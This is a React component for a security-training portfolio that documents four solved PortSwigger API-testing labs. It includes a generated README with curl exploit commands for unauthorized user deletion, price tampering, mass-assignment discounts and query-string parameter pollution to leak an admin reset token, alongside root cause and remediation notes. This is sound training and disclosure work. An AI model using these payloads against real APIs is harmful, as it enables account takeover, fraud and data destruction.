import React, { useEffect, useMemo, useState } from 'react';
import {
  CheckCircle2,
  Clock,
  Copy,
  Check,
  Download,
  Maximize2,
  ArrowRight,
  ShieldCheck,
  FileText,
  Terminal,
  Images,
  Code2,
} from 'lucide-react';
import { EvidencePhase, LabEntry } from '../data/labsData';
import { LabSandbox } from './LabSandbox';
import { LabTwoSandbox } from './LabTwoSandbox';
import { LabThreeSandbox } from './LabThreeSandbox';
import { LabFourSandbox } from './LabFourSandbox';

export type DossierPageId = 'brief' | 'walkthrough' | 'sandbox' | 'remediation' | 'export';

interface LabDossierProps {
  lab: LabEntry;
  activePage: DossierPageId;
  onChangePage: (page: DossierPageId) => void;
  onSelectLab: (labId: string) => void;
  onOpenLightbox: (url: string, title: string, caption: string, stepIndex?: number) => void;
}

const DOSSIER_PAGES: { id: DossierPageId; label: string; icon: React.ComponentType<{ className?: string }> }[] = [
  { id: 'brief', label: '01. Brief & Attack Chain', icon: FileText },
  { id: 'walkthrough', label: '02. Walkthrough & Evidence', icon: Images },
  { id: 'sandbox', label: '03. Live Lab Sandbox', icon: Terminal },
  { id: 'remediation', label: '04. Payloads & Fix', icon: ShieldCheck },
  { id: 'export', label: '05. Repo README Export', icon: Code2 },
];

export const LabDossier: React.FC<LabDossierProps> = ({
  lab,
  activePage,
  onChangePage,
  onSelectLab,
  onOpenLightbox,
}) => {
  const [phaseFilter, setPhaseFilter] = useState<'all' | EvidencePhase>('all');
  const [copiedKey, setCopiedKey] = useState<string | null>(null);
  const [readmeMode, setReadmeMode] = useState<'rendered' | 'raw'>('raw');

  const isSolved = lab.status === 'solved';

  useEffect(() => {
    setPhaseFilter('all');
  }, [lab.id]);

  const filteredSteps = useMemo(() => {
    if (phaseFilter === 'all') return lab.evidenceSteps;
    return lab.evidenceSteps.filter((step) => step.phase === phaseFilter);
  }, [lab.evidenceSteps, phaseFilter]);

  const markdownRepoContent = useMemo(() => {
    return `# PortSwigger Web Security Academy — API Testing Lab Portfolio

> **Author:** Muhammed Abdulazeez  
> **Scope:** 4 of 4 Documented Labs Solved (PortSwigger API Testing Track)

## Lab Progress Tracker (4 / 4 Solved)

| # | Lab Title | Category | Difficulty | Status |
|---|-----------|----------|------------|--------|
| 01 | Exploiting an API endpoint using documentation | API Documentation | Apprentice | Solved |
| 02 | Finding and exploiting an unused API endpoint | Identifying API Endpoints | Apprentice | Solved |
| 03 | Exploiting a mass assignment vulnerability | Mass Assignment | Practitioner | Solved |
| 04 | Exploiting server-side parameter pollution in a query string | Server-Side Parameter Pollution | Practitioner | Solved |

---

## Lab 01: Exploiting an API endpoint using documentation

- **Status:** Solved
- **Difficulty:** Apprentice
- **CWE:** CWE-284 · Improper Access Control
- **Target Host:** \`0aa100fc033c115680072b3a00350085.web-security-academy.net\`
- **Provided Credentials:** \`wiener:peter\`
- **Objective:** Discover exposed API documentation and delete the \`carlos\` user account.

### Attack Chain

1. **Reconnaissance:** Logged in as \`wiener:peter\` at \`/login\` and updated the account email on \`/my-account\`.
2. **Proxy Capture:** Observed \`PATCH /api/user/wiener\` in Burp Suite Professional HTTP History (\`200 OK\`, JSON response).
3. **Path Truncation Fuzzing (Burp Repeater):**
   - \`PATCH /api/user\` → \`400 Bad Request\` (\`{"error":"Malformed URL: expecting an identifier"}\`)
   - \`PATCH /api\` → \`302 Found\` with \`Location: /api/\`
4. **Documentation Discovery:** Navigating to \`/api/\` revealed interactive REST API documentation exposing \`GET\`, \`DELETE\`, and \`PATCH\` on \`/user/[username: String]\`.
5. **Exploitation:** Executed \`DELETE /api/user/carlos\` while authenticated only as \`wiener\`.

\`\`\`bash
curl -vgw "\\n" -X DELETE \\
  'https://0aa100fc033c115680072b3a00350085.web-security-academy.net/api/user/carlos' \\
  -H 'Cookie: session=<SESSION_COOKIE>' \\
  -d '{}'
\`\`\`

---

## Lab 02: Finding and exploiting an unused API endpoint

- **Status:** Solved
- **Difficulty:** Apprentice
- **CWE:** CWE-284 · HTTP Method Tampering
- **Target Host:** \`0a1d00f103454e11810ad90600e40017.web-security-academy.net\`
- **Provided Credentials:** \`wiener:peter\`
- **Objective:** Exploit a hidden API endpoint to purchase the \`Lightweight l33t Leather Jacket\` ($1337.00) with $0.00 store credit.

### Attack Chain

1. **Reconnaissance:** Viewed \`/product?productId=1\` and captured \`GET /api/products/1/price\` in Burp Repeater.
2. **HTTP Verb Enumeration:** Sent \`OPTIONS /api/products/1/price\` → \`405 Method Not Allowed\` with \`Allow: GET, PATCH\`.
3. **Authentication Check:** Unauthenticated \`PATCH\` returned \`401 Unauthorized\`; signed in as \`wiener:peter\` ($0.00 store credit).
4. **Error-Driven Payload Discovery (on \`productId=2\`):**
   - Missing header → \`400 Only 'application/json' Content-Type is supported\`
   - Empty body → \`500 Internal Server Error\`
   - Malformed JSON → \`400 Could not parse JSON\`
5. **Exploitation:** Sent \`PATCH /api/products/1/price\` with \`Content-Type: application/json\` and \`{"price":0}\` → \`200 OK {"price":"$0.00"}\`, added jacket to cart, and placed order.

\`\`\`bash
curl -vgw "\\n" -X PATCH \\
  'https://0a1d00f103454e11810ad90600e40017.web-security-academy.net/api/products/1/price' \\
  -H 'Cookie: session=<SESSION_COOKIE>' \\
  -H 'Content-Type: application/json' \\
  -d '{"price":0}'
\`\`\`

---

## Lab 03: Exploiting a mass assignment vulnerability

- **Status:** Solved
- **Difficulty:** Practitioner
- **CWE:** CWE-915 · Mass Assignment
- **Target Host:** \`0a5b004f031d111581fe1676006d0024.web-security-academy.net\`
- **Provided Credentials:** \`wiener:peter\`
- **Objective:** Purchase the \`Lightweight l33t Leather Jacket\` ($1337.00) with $0.00 store credit via mass assignment on \`/api/checkout\`.

### Attack Chain

1. **Baseline Traffic:** Logged in as \`wiener:peter\`, added \`productId=1\` to cart, clicked **Place order** → \`POST /api/checkout\` redirected to \`/cart?err=INSUFFICIENT_FUNDS\`.
2. **Schema Inspection:** Replayed \`GET /api/checkout\` in Repeater Tab 1 → response exposed \`"chosen_discount":{"percentage":0}\` alongside \`chosen_products\`.
3. **Syntax & Field Fuzzing:** Tested \`chosen_discount\` in \`POST /api/checkout\`, resolved parser error \`Expected '}' but got ',' at [line 5, column 50]\` caused by a trailing comma.
4. **Verification:** Submitted valid JSON appending \`"chosen_discount":{"percentage":100}\` → \`HTTP/2 201 Created\` with \`Location: /cart/order-confirmation?order-confirmed=true\`.

\`\`\`bash
curl -vgw "\\n" -X POST \\
  'https://0a5b004f031d111581fe1676006d0024.web-security-academy.net/api/checkout' \\
  -H 'Cookie: session=<SESSION_COOKIE>' \\
  -H 'Content-Type: text/plain;charset=UTF-8' \\
  -d '{"chosen_products":[{"product_id":"1","quantity":1}],"chosen_discount":{"percentage":100}}'
\`\`\`

---

## Lab 04: Exploiting server-side parameter pollution in a query string

- **Status:** Solved
- **Difficulty:** Practitioner
- **CWE:** CWE-20 · Improper Input Validation
- **Target Host:** \`0a06008103597abb8100acfe009b0035.web-security-academy.net\`
- **Credentials:** None seeded (Forgot Password reset flow)
- **Objective:** Obtain the \`administrator\` password reset token via query-string parameter pollution and delete \`carlos\`.

### Attack Chain

1. **Baseline Reset Flow:** Submitted \`administrator\` at \`/forgot-password\` → \`200 OK {"type":"email","result":"*****@normal-user.net"}\`.
2. **Query-String Injection & Truncation:** Tested \`username=administrator%26x=y\` (\`400 Parameter is not supported.\`) and \`username=administrator%23\` (\`400 Field not specified.\`).
3. **JS Client Discovery:** Inspecting \`/static/js/forgotPassword.js\` revealed the internal \`reset_token\` parameter name.
4. **Verification:** Sent \`username=administrator%26field=reset_token\` → \`{"type":"reset_token","result":"8rbji4sx6wj6nezdvro7a8xjijdwaosp"}\`, reset admin password, signed in, and clicked Delete on \`carlos\`.

\`\`\`bash
curl -vgw "\\n" -X POST \\
  'https://0a06008103597abb8100acfe009b0035.web-security-academy.net/forgot-password' \\
  -H 'Cookie: session=<SESSION_COOKIE>' \\
  -H 'Content-Type: application/x-www-form-urlencoded' \\
  --data-raw 'csrf=<CSRF_TOKEN>&username=administrator%26field=reset_token'
\`\`\`
`;
  }, []);

  const handleCopy = async (text: string, key: string) => {
    try {
      await navigator.clipboard.writeText(text);
      setCopiedKey(key);
      setTimeout(() => setCopiedKey(null), 1800);
    } catch {
      // Fallback ignored in restricted frames
    }
  };

  const handleDownloadMarkdown = () => {
    const blob = new Blob([markdownRepoContent], { type: 'text/markdown;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'README.md';
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  return (
    <section id="dossier" className="py-12 sm:py-16 bg-white border-b border-slate-200">
      <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
        {/* Lab Dossier Header */}
        <div className="flex flex-col lg:flex-row lg:items-end justify-between gap-6 pb-8 border-b border-slate-200">
          <div>
            <div className="flex flex-wrap items-center gap-2 text-xs text-slate-500 mb-2">
              <span className="font-mono font-semibold text-slate-900">Lab {lab.number}</span>
              <span aria-hidden="true">·</span>
              <span>{lab.category}</span>
              <span aria-hidden="true">·</span>
              <span>{lab.difficulty}</span>
              <span aria-hidden="true">·</span>
              <span className="font-mono">{lab.cwe}</span>
              <span aria-hidden="true">·</span>
              {isSolved ? (
                <span className="inline-flex items-center gap-1 font-semibold text-emerald-700">
                  <CheckCircle2 className="w-3.5 h-3.5" aria-hidden="true" />
                  <span>Solved</span>
                </span>
              ) : (
                <span className="inline-flex items-center gap-1 font-medium text-slate-600">
                  <Clock className="w-3.5 h-3.5" aria-hidden="true" />
                  <span>Queued</span>
                </span>
              )}
            </div>

            <h2 className="font-display text-2xl sm:text-3xl font-bold tracking-tight text-slate-900">
              {lab.title}
            </h2>
            <p className="mt-2 text-sm text-slate-600 max-w-3xl leading-relaxed">
              {lab.summary}
            </p>
          </div>

          {!isSolved && (
            <button
              type="button"
              onClick={() => onSelectLab('lab-04')}
              className="inline-flex items-center gap-2 px-4 py-2 text-xs font-semibold text-white bg-orange-600 hover:bg-orange-700 rounded-lg transition-colors whitespace-nowrap shrink-0 cursor-pointer self-start lg:self-auto"
            >
              <span>Return to Solved Lab 04</span>
              <ArrowRight className="w-3.5 h-3.5" aria-hidden="true" />
            </button>
          )}
        </div>

        {/* If Lab 02–05 is selected, show its structured Pre-Engagement Dossier */}
        {!isSolved ? (
          <div className="mt-8 grid grid-cols-1 lg:grid-cols-12 gap-8">
            <div className="lg:col-span-7 space-y-6">
              <div className="p-6 rounded-xl border border-slate-200 bg-slate-50/60">
                <h3 className="font-display text-base font-bold text-slate-900 mb-2">
                  Target Objective & Planned Vector
                </h3>
                <p className="text-sm text-slate-700 leading-relaxed">{lab.objective}</p>
                <div className="mt-4 pt-4 border-t border-slate-200">
                  <div className="text-xs font-medium text-slate-500 mb-1.5">Expected Attack Path</div>
                  <div className="p-3 bg-slate-900 text-slate-100 rounded-lg font-mono text-xs overflow-x-auto">
                    {lab.expectedVector}
                  </div>
                </div>
              </div>

              <div className="border border-slate-200 rounded-xl overflow-hidden">
                <div className="px-5 py-3.5 bg-slate-50 border-b border-slate-200">
                  <h3 className="font-display text-sm font-bold text-slate-900">
                    Scoped API Endpoints
                  </h3>
                </div>
                <table className="w-full text-left text-xs">
                  <thead className="bg-white border-b border-slate-200 text-slate-500">
                    <tr>
                      <th className="py-2.5 px-4 font-semibold">Verb</th>
                      <th className="py-2.5 px-4 font-semibold">Path</th>
                      <th className="py-2.5 px-4 font-semibold">Notes</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-200">
                    {lab.discoveredEndpoints.map((ep) => (
                      <tr key={`${ep.verb}-${ep.path}`}>
                        <td className="py-3 px-4 font-mono font-semibold text-orange-700">
                          {ep.verb}
                        </td>
                        <td className="py-3 px-4 font-mono text-slate-900">{ep.path}</td>
                        <td className="py-3 px-4 text-slate-600">{ep.notes}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>

            <div className="lg:col-span-5 space-y-6">
              <div className="p-6 rounded-xl border border-slate-200 bg-white">
                <div className="flex items-center gap-2 text-xs font-semibold text-slate-700 mb-2">
                  <Clock className="w-4 h-4 text-slate-500" aria-hidden="true" />
                  <span>Lab Status: Queued in Repository</span>
                </div>
                <p className="text-sm text-slate-600 leading-relaxed">
                  This lab slot is reserved in the single-page portfolio structure. Once solved in Burp Suite, screenshots, raw HTTP/2 exchanges, and an interactive sandbox module will populate here automatically.
                </p>

                <div className="mt-5 pt-5 border-t border-slate-100">
                  <h4 className="text-xs font-semibold text-slate-900 mb-2">
                    Planned Remediation Baseline
                  </h4>
                  {lab.remediationItems.map((item) => (
                    <div key={item.title} className="text-xs text-slate-600 space-y-1">
                      <p className="font-semibold text-slate-800">{item.title}</p>
                      <p>{item.detail}</p>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>
        ) : (
          /* LAB 01 MULTI-PAGE WORKSPACE */
          <div className="mt-8">
            {/* Multi-Page Segmented Control */}
            <div
              className="flex items-center gap-1.5 p-1.5 bg-slate-100 border border-slate-200 rounded-xl overflow-x-auto mb-8"
              role="tablist"
              aria-label="Lab 01 documentation pages"
            >
              {DOSSIER_PAGES.map((page) => {
                const Icon = page.icon;
                const isActive = activePage === page.id;
                return (
                  <button
                    key={page.id}
                    type="button"
                    role="tab"
                    aria-selected={isActive}
                    onClick={() => onChangePage(page.id)}
                    className={`inline-flex items-center gap-2 px-3.5 py-2 text-xs font-semibold rounded-lg transition-colors whitespace-nowrap shrink-0 cursor-pointer ${
                      isActive
                        ? 'bg-white text-slate-900 shadow-xs'
                        : 'text-slate-600 hover:text-slate-900'
                    }`}
                  >
                    <Icon
                      className={`w-3.5 h-3.5 ${isActive ? 'text-orange-600' : 'text-slate-400'}`}
                    />
                    <span>{page.label}</span>
                  </button>
                );
              })}
            </div>

            {/* PAGE 1: BRIEF & ATTACK CHAIN */}
            {activePage === 'brief' && (
              <div className="space-y-8">
                <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
                  <div className="lg:col-span-7 space-y-6">
                    <div className="p-6 rounded-xl border border-slate-200 bg-slate-50/70">
                      <h3 className="font-display text-lg font-bold text-slate-900 mb-3">
                        Engagement Brief
                      </h3>
                      <dl className="grid grid-cols-1 sm:grid-cols-2 gap-4 text-xs">
                        <div>
                          <dt className="text-slate-500">Target Application</dt>
                          <dd className="mt-1 font-mono text-slate-900 break-all">
                            {lab.targetHost}
                          </dd>
                        </div>
                        <div>
                          <dt className="text-slate-500">Seeded Account</dt>
                          <dd className="mt-1 font-mono text-slate-900">{lab.credentials}</dd>
                        </div>
                        <div>
                          <dt className="text-slate-500">Target Asset / Account</dt>
                          <dd className="mt-1 font-mono text-slate-900">{lab.targetAccount}</dd>
                        </div>
                        <div>
                          <dt className="text-slate-500">Tooling Used</dt>
                          <dd className="mt-1 font-medium text-slate-900">
                            Burp Suite Pro v2022.8.2 · Firefox Proxy
                          </dd>
                        </div>
                      </dl>
                      <div className="mt-5 pt-4 border-t border-slate-200">
                        <div className="text-xs text-slate-500 mb-1">Mission Objective</div>
                        <p className="text-sm font-medium text-slate-900">{lab.objective}</p>
                      </div>
                    </div>

                    {/* Exposed API Documentation Table */}
                    <div className="border border-slate-200 rounded-xl overflow-hidden bg-white">
                      <div className="px-5 py-3.5 bg-slate-50 border-b border-slate-200 flex items-center justify-between">
                        <h3 className="font-display text-sm font-bold text-slate-900">
                          Discovered Endpoints
                        </h3>
                        <span className="text-xs font-mono text-slate-500">REST API</span>
                      </div>
                      <div className="overflow-x-auto">
                        <table className="w-full text-left text-xs">
                          <thead className="border-b border-slate-200 text-slate-500 bg-white">
                            <tr>
                              <th className="py-2.5 px-4 font-semibold">Verb</th>
                              <th className="py-2.5 px-4 font-semibold">Endpoint</th>
                              <th className="py-2.5 px-4 font-semibold">Parameters</th>
                              <th className="py-2.5 px-4 font-semibold">Response</th>
                            </tr>
                          </thead>
                          <tbody className="divide-y divide-slate-200">
                            {lab.discoveredEndpoints.map((ep) => (
                              <tr key={`${ep.verb}-${ep.path}`} className="hover:bg-slate-50">
                                <td className="py-3 px-4 font-mono font-semibold text-orange-700">
                                  {ep.verb}
                                </td>
                                <td className="py-3 px-4 font-mono text-slate-900">{ep.path}</td>
                                <td className="py-3 px-4 font-mono text-slate-600">
                                  {ep.parameters}
                                </td>
                                <td className="py-3 px-4 font-mono text-slate-700">
                                  {ep.response}
                                </td>
                              </tr>
                            ))}
                          </tbody>
                        </table>
                      </div>
                    </div>
                  </div>

                  {/* Right Column: Dynamic Attack Chain Diagram */}
                  <div className="lg:col-span-5 p-6 rounded-xl border border-slate-200 bg-white space-y-5">
                    <h3 className="font-display text-lg font-bold text-slate-900">
                      {lab.id === 'lab-01'
                        ? 'Path-Truncation Attack Chain'
                        : lab.id === 'lab-02'
                          ? 'Method & Error-Driven Attack Chain'
                          : lab.id === 'lab-03'
                            ? 'Mass Assignment Attack Chain'
                            : 'Query-String Pollution Attack Chain'}
                    </h3>
                    <div className="space-y-3">
                      {(lab.attackChain ?? []).map((node) => (
                        <div
                          key={node.step}
                          className="p-3.5 rounded-lg border border-slate-200 bg-slate-50"
                        >
                          <div className="flex items-center justify-between gap-2 text-xs mb-1">
                            <span className="font-mono font-semibold text-slate-500 tabular-nums">
                              Step {node.step}
                            </span>
                            <span className="font-mono text-orange-700 font-medium">{node.res}</span>
                          </div>
                          <div className="font-mono text-xs font-semibold text-slate-900">
                            {node.req}
                          </div>
                          <p className="mt-1 text-xs text-slate-600">{node.note}</p>
                        </div>
                      ))}
                    </div>

                    <div className="pt-2 flex flex-wrap gap-3">
                      <button
                        type="button"
                        onClick={() => onChangePage('walkthrough')}
                        className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold text-white bg-slate-900 hover:bg-slate-800 rounded-lg transition-colors cursor-pointer"
                      >
                        <span>View {lab.evidenceSteps.length} Screenshots</span>
                        <ArrowRight className="w-3.5 h-3.5" />
                      </button>
                      <button
                        type="button"
                        onClick={() => onChangePage('sandbox')}
                        className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold text-orange-700 bg-orange-50 hover:bg-orange-100 rounded-lg transition-colors cursor-pointer"
                      >
                        <span>Try Live Sandbox</span>
                      </button>
                    </div>
                  </div>
                </div>
              </div>
            )}

            {/* PAGE 2: WALKTHROUGH & EVIDENCE */}
            {activePage === 'walkthrough' && (
              <div className="space-y-6">
                <div className="flex flex-wrap items-center justify-between gap-4">
                  <div className="flex flex-wrap items-center gap-1.5 p-1 bg-slate-100 rounded-lg">
                    {[
                      { id: 'all', label: `All ${lab.evidenceSteps.length} Steps` },
                      { id: 'recon', label: 'Recon & Proxy' },
                      {
                        id: 'fuzzing',
                        label:
                          lab.id === 'lab-01'
                            ? 'Path Fuzzing'
                            : lab.id === 'lab-02'
                              ? 'Method & Error Fuzzing'
                              : lab.id === 'lab-03'
                                ? 'Schema & Error Fuzzing'
                                : 'Parameter Pollution Fuzzing',
                      },
                      { id: 'exploit', label: 'Exploitation' },
                      { id: 'verification', label: 'Verification' },
                    ].map((tab) => (
                      <button
                        key={tab.id}
                        type="button"
                        onClick={() => setPhaseFilter(tab.id as 'all' | EvidencePhase)}
                        className={`px-3 py-1.5 text-xs font-medium rounded-md transition-colors whitespace-nowrap shrink-0 cursor-pointer ${
                          phaseFilter === tab.id
                            ? 'bg-white text-slate-900 shadow-xs'
                            : 'text-slate-600 hover:text-slate-900'
                        }`}
                      >
                        {tab.label}
                      </button>
                    ))}
                  </div>
                  <div className="text-xs text-slate-500 font-mono tabular-nums">
                    Showing {filteredSteps.length} of {lab.evidenceSteps.length} captures
                  </div>
                </div>

                <div className="space-y-6">
                  {filteredSteps.map((step) => {
                    const globalIdx = lab.evidenceSteps.findIndex((s) => s.id === step.id);
                    return (
                      <article
                        key={step.id}
                        className="p-5 sm:p-6 rounded-xl border border-slate-200 bg-white grid grid-cols-1 lg:grid-cols-12 gap-6 items-start"
                      >
                        <div className="lg:col-span-6 space-y-3">
                          <div className="flex items-center gap-2 text-xs text-slate-500">
                            <span className="font-mono font-semibold text-orange-600 tabular-nums">
                              Step {String(step.stepNumber).padStart(2, '0')}
                            </span>
                            <span aria-hidden="true">·</span>
                            <span>{step.phaseLabel}</span>
                            <span aria-hidden="true">·</span>
                            <span className="font-mono tabular-nums">{step.timestamp}</span>
                          </div>

                          <h3 className="font-display text-lg font-bold text-slate-900">
                            {step.title}
                          </h3>

                          <p className="text-sm text-slate-600 leading-relaxed">{step.summary}</p>

                          {step.httpSnippet && (
                            <div className="pt-2 grid grid-cols-1 gap-3">
                              <div className="rounded-lg bg-[#0F172A] border border-slate-800 overflow-hidden">
                                <div className="px-3 py-1.5 bg-[#1E293B] text-[11px] font-mono text-slate-300 flex items-center justify-between">
                                  <span>{step.httpSnippet.requestTitle}</span>
                                  <span>{step.httpSnippet.responseTitle}</span>
                                </div>
                                <div className="p-3 grid grid-cols-1 md:grid-cols-2 gap-3 text-[11px] font-mono">
                                  <pre className="text-sky-300 overflow-x-auto whitespace-pre-wrap">
                                    {step.httpSnippet.requestRaw}
                                  </pre>
                                  <pre className="text-emerald-300 overflow-x-auto whitespace-pre-wrap border-t md:border-t-0 md:border-l border-slate-800 pt-2 md:pt-0 md:pl-3">
                                    {step.httpSnippet.responseRaw}
                                  </pre>
                                </div>
                              </div>
                            </div>
                          )}
                        </div>

                        <div className="lg:col-span-6">
                          <div className="rounded-lg border border-slate-200 overflow-hidden bg-slate-900 group relative">
                            <img
                              src={step.screenshotUrl}
                              alt={step.title}
                              referrerPolicy="no-referrer"
                              onClick={() =>
                                onOpenLightbox(
                                  step.screenshotUrl,
                                  `Step ${String(step.stepNumber).padStart(2, '0')} — ${step.title}`,
                                  step.caption,
                                  globalIdx
                                )
                              }
                              className="w-full h-60 sm:h-72 object-cover object-top cursor-zoom-in transition-transform duration-200 group-hover:scale-[1.01]"
                            />
                            <button
                              type="button"
                              onClick={() =>
                                onOpenLightbox(
                                  step.screenshotUrl,
                                  `Step ${String(step.stepNumber).padStart(2, '0')} — ${step.title}`,
                                  step.caption,
                                  globalIdx
                                )
                              }
                              aria-label={`Inspect ${step.title} fullscreen`}
                              className="absolute top-3 right-3 p-2 rounded-lg bg-slate-900/80 text-white hover:bg-orange-600 transition-colors cursor-pointer"
                            >
                              <Maximize2 className="w-4 h-4" />
                            </button>
                          </div>
                          <p className="mt-2 text-xs text-slate-500">{step.caption}</p>
                        </div>
                      </article>
                    );
                  })}
                </div>
              </div>
            )}

            {/* PAGE 3: LIVE LAB SANDBOX */}
            {activePage === 'sandbox' &&
              (lab.id === 'lab-04' ? (
                <LabFourSandbox />
              ) : lab.id === 'lab-03' ? (
                <LabThreeSandbox />
              ) : lab.id === 'lab-02' ? (
                <LabTwoSandbox />
              ) : (
                <LabSandbox />
              ))}

            {/* PAGE 4: PAYLOADS & REMEDIATION */}
            {activePage === 'remediation' && (
              <div id="remediation" className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
                <div className="lg:col-span-6 space-y-6">
                  <div className="rounded-xl bg-[#0F172A] border border-slate-800 overflow-hidden">
                    <div className="px-4 py-3 bg-[#1E293B] border-b border-slate-700 flex items-center justify-between">
                      <span className="text-xs font-semibold text-slate-100">
                        Exploitation cURL Payload
                      </span>
                      <button
                        type="button"
                        onClick={() => handleCopy(lab.curlCommand || '', 'curl')}
                        className="inline-flex items-center gap-1.5 px-2.5 py-1 text-xs font-medium text-slate-200 bg-slate-800 hover:bg-slate-700 rounded transition-colors cursor-pointer"
                      >
                        {copiedKey === 'curl' ? (
                          <>
                            <Check className="w-3.5 h-3.5 text-emerald-400" />
                            <span>Copied</span>
                          </>
                        ) : (
                          <>
                            <Copy className="w-3.5 h-3.5" />
                            <span>Copy</span>
                          </>
                        )}
                      </button>
                    </div>
                    <pre className="p-4 text-xs font-mono text-emerald-300 overflow-x-auto whitespace-pre-wrap">
                      {lab.curlCommand}
                    </pre>
                  </div>

                  <div className="p-6 rounded-xl border border-slate-200 bg-slate-50/70 space-y-3">
                    <h3 className="font-display text-base font-bold text-slate-900">
                      Root Cause Analysis
                    </h3>
                    <p className="text-sm text-slate-600 leading-relaxed">
                      Two weaknesses chained together to make exploitation possible:
                    </p>
                    <ul className="space-y-2 text-sm text-slate-700 list-disc pl-5">
                      {(lab.rootCausePoints ?? []).map((pt) => (
                        <li key={pt.title}>
                          <strong>{pt.title}:</strong> {pt.detail}
                        </li>
                      ))}
                    </ul>
                  </div>
                </div>

                <div className="lg:col-span-6 space-y-4">
                  <h3 className="font-display text-lg font-bold text-slate-900">
                    Defensive Engineering Controls
                  </h3>
                  {lab.remediationItems.map((item, idx) => (
                    <div
                      key={item.title}
                      className="p-5 rounded-xl border border-slate-200 bg-white space-y-1.5"
                    >
                      <div className="text-xs font-mono font-semibold text-orange-600 tabular-nums">
                        Control 0{idx + 1}
                      </div>
                      <h4 className="font-display text-base font-bold text-slate-900">
                        {item.title}
                      </h4>
                      <p className="text-sm text-slate-600 leading-relaxed">{item.detail}</p>
                    </div>
                  ))}
                </div>
              </div>
            )}

            {/* PAGE 5: REPO README EXPORT */}
            {activePage === 'export' && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-4">
                  <div>
                    <h3 className="font-display text-lg font-bold text-slate-900">
                      GitHub Portfolio Repository Export
                    </h3>
                    <p className="text-xs text-slate-600 mt-0.5">
                      Ready-to-commit <code className="font-mono">README.md</code> authored by Muhammed Abdulazeez covering all 4 solved labs (Labs 01 through 04).
                    </p>
                  </div>

                  <div className="flex flex-wrap items-center gap-2">
                    <div className="flex items-center gap-1 p-1 bg-slate-100 rounded-lg">
                      <button
                        type="button"
                        onClick={() => setReadmeMode('raw')}
                        className={`px-3 py-1 text-xs font-medium rounded-md transition-colors cursor-pointer ${
                          readmeMode === 'raw' ? 'bg-white text-slate-900 shadow-xs' : 'text-slate-600'
                        }`}
                      >
                        Raw Markdown
                      </button>
                      <button
                        type="button"
                        onClick={() => setReadmeMode('rendered')}
                        className={`px-3 py-1 text-xs font-medium rounded-md transition-colors cursor-pointer ${
                          readmeMode === 'rendered'
                            ? 'bg-white text-slate-900 shadow-xs'
                            : 'text-slate-600'
                        }`}
                      >
                        Structured Preview
                      </button>
                    </div>

                    <button
                      type="button"
                      onClick={() => handleCopy(markdownRepoContent, 'readme')}
                      className="inline-flex items-center gap-1.5 px-3.5 py-2 text-xs font-semibold text-slate-800 bg-white border border-slate-200 hover:border-slate-300 rounded-lg transition-colors cursor-pointer"
                    >
                      {copiedKey === 'readme' ? (
                        <>
                          <Check className="w-3.5 h-3.5 text-emerald-700" />
                          <span>Copied Markdown</span>
                        </>
                      ) : (
                        <>
                          <Copy className="w-3.5 h-3.5" />
                          <span>Copy README.md</span>
                        </>
                      )}
                    </button>

                    <button
                      type="button"
                      onClick={handleDownloadMarkdown}
                      className="inline-flex items-center gap-1.5 px-3.5 py-2 text-xs font-semibold text-white bg-slate-900 hover:bg-orange-600 rounded-lg transition-colors cursor-pointer"
                    >
                      <Download className="w-3.5 h-3.5" />
                      <span>Download README.md</span>
                    </button>
                  </div>
                </div>

                {readmeMode === 'raw' ? (
                  <pre className="p-5 rounded-xl bg-[#0F172A] text-slate-100 border border-slate-800 text-xs font-mono overflow-x-auto leading-relaxed">
                    {markdownRepoContent}
                  </pre>
                ) : (
                  <div className="p-6 rounded-xl border border-slate-200 bg-slate-50 space-y-4 text-sm text-slate-700">
                    <h4 className="font-display text-xl font-bold text-slate-900">
                      Muhammed Abdulazeez — API Testing Lab Portfolio (4 / 4 Solved)
                    </h4>
                    <p>
                      Documents all 4 completed labs on one page: Lab 01 (<code className="font-mono text-xs">DELETE /api/user/carlos</code>), Lab 02 (<code className="font-mono text-xs">PATCH /api/products/1/price</code>), Lab 03 (<code className="font-mono text-xs">POST /api/checkout</code>), and Lab 04 (<code className="font-mono text-xs">POST /forgot-password</code>).
                    </p>
                    <div className="space-y-2">
                      <div className="p-3.5 rounded-lg bg-white border border-slate-200 font-mono text-xs text-slate-800">
                        Lab 01: PATCH /api/user/wiener -&gt; PATCH /api/user (400) -&gt; PATCH /api (302 -&gt; /api/) -&gt; DELETE /api/user/carlos (Solved)
                      </div>
                      <div className="p-3.5 rounded-lg bg-white border border-slate-200 font-mono text-xs text-slate-800">
                        Lab 02: GET /api/products/1/price -&gt; OPTIONS (405 Allow: GET, PATCH) -&gt; PATCH {"{\"price\":0}"} (200 OK) -&gt; Order $0.00 (Solved)
                      </div>
                      <div className="p-3.5 rounded-lg bg-white border border-slate-200 font-mono text-xs text-slate-800">
                        Lab 03: GET /api/checkout -&gt; observe chosen_discount -&gt; POST /api/checkout {"{\"chosen_discount\":{\"percentage\":100}}"} (201 Created) (Solved)
                      </div>
                      <div className="p-3.5 rounded-lg bg-white border border-slate-200 font-mono text-xs text-slate-800">
                        Lab 04: POST /forgot-password (%23 -&gt; Field not specified) -&gt; %26field=reset_token -&gt; reset administrator -&gt; delete carlos (Solved)
                      </div>
                    </div>
                  </div>
                )}
              </div>
            )}
          </div>
        )}
      </div>
    </section>
  );
};
